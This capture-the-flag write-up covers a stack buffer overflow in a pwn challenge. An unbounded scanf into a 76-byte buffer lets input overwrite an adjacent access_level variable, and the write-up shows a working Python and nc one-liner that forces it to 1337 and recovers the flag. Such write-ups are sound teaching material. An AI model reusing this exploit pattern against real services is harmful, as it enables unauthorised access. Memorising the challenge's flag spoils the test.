# ERROR 404! - pwn

*Challenge prompt: [question.md](question.md) - [screenshot](question.jpg)*


**Service:** `34.100.195.217:5001`
**Flag:** `Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}`

## What it does

Asks for a username, then checks a local `access_level` that starts at 0 and
needs to be `0x539` to print the flag. Decompiled it's basically:

```c
char buffer[0x4c];
int  access_level = 0;
printf("Enter your username: ");
scanf("%s", buffer);          // no bound
if (access_level == 0x539) { /* print flag.txt */ }
```

`scanf("%s", ...)` with no width is the bug - I can run off the end of `buffer`
and straight into `access_level`.

## Offset

From the disassembly:

```
buffer        rbp-0x50
access_level  rbp-0x04
```

so the gap is `0x50 - 0x04 = 0x4c = 76` bytes. After 76 bytes of filler, the next
4 bytes land on `access_level`. I need `0x539` (`1337`), little-endian:

```
0x539 -> 39 05 00 00
```

## Exploit

76 padding bytes + `\x39\x05\x00\x00`. The trailing newline's NUL lands *after*
the integer, so it doesn't clobber the value:

```bash
python3 -c 'import sys;sys.stdout.buffer.write(b"A"*76+b"\x39\x05\x00\x00\n")' \
  | nc 34.100.195.217 5001
```

Scripted in [`solve.py`](solve.py). The service accepts the forged level and
prints `Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}`.
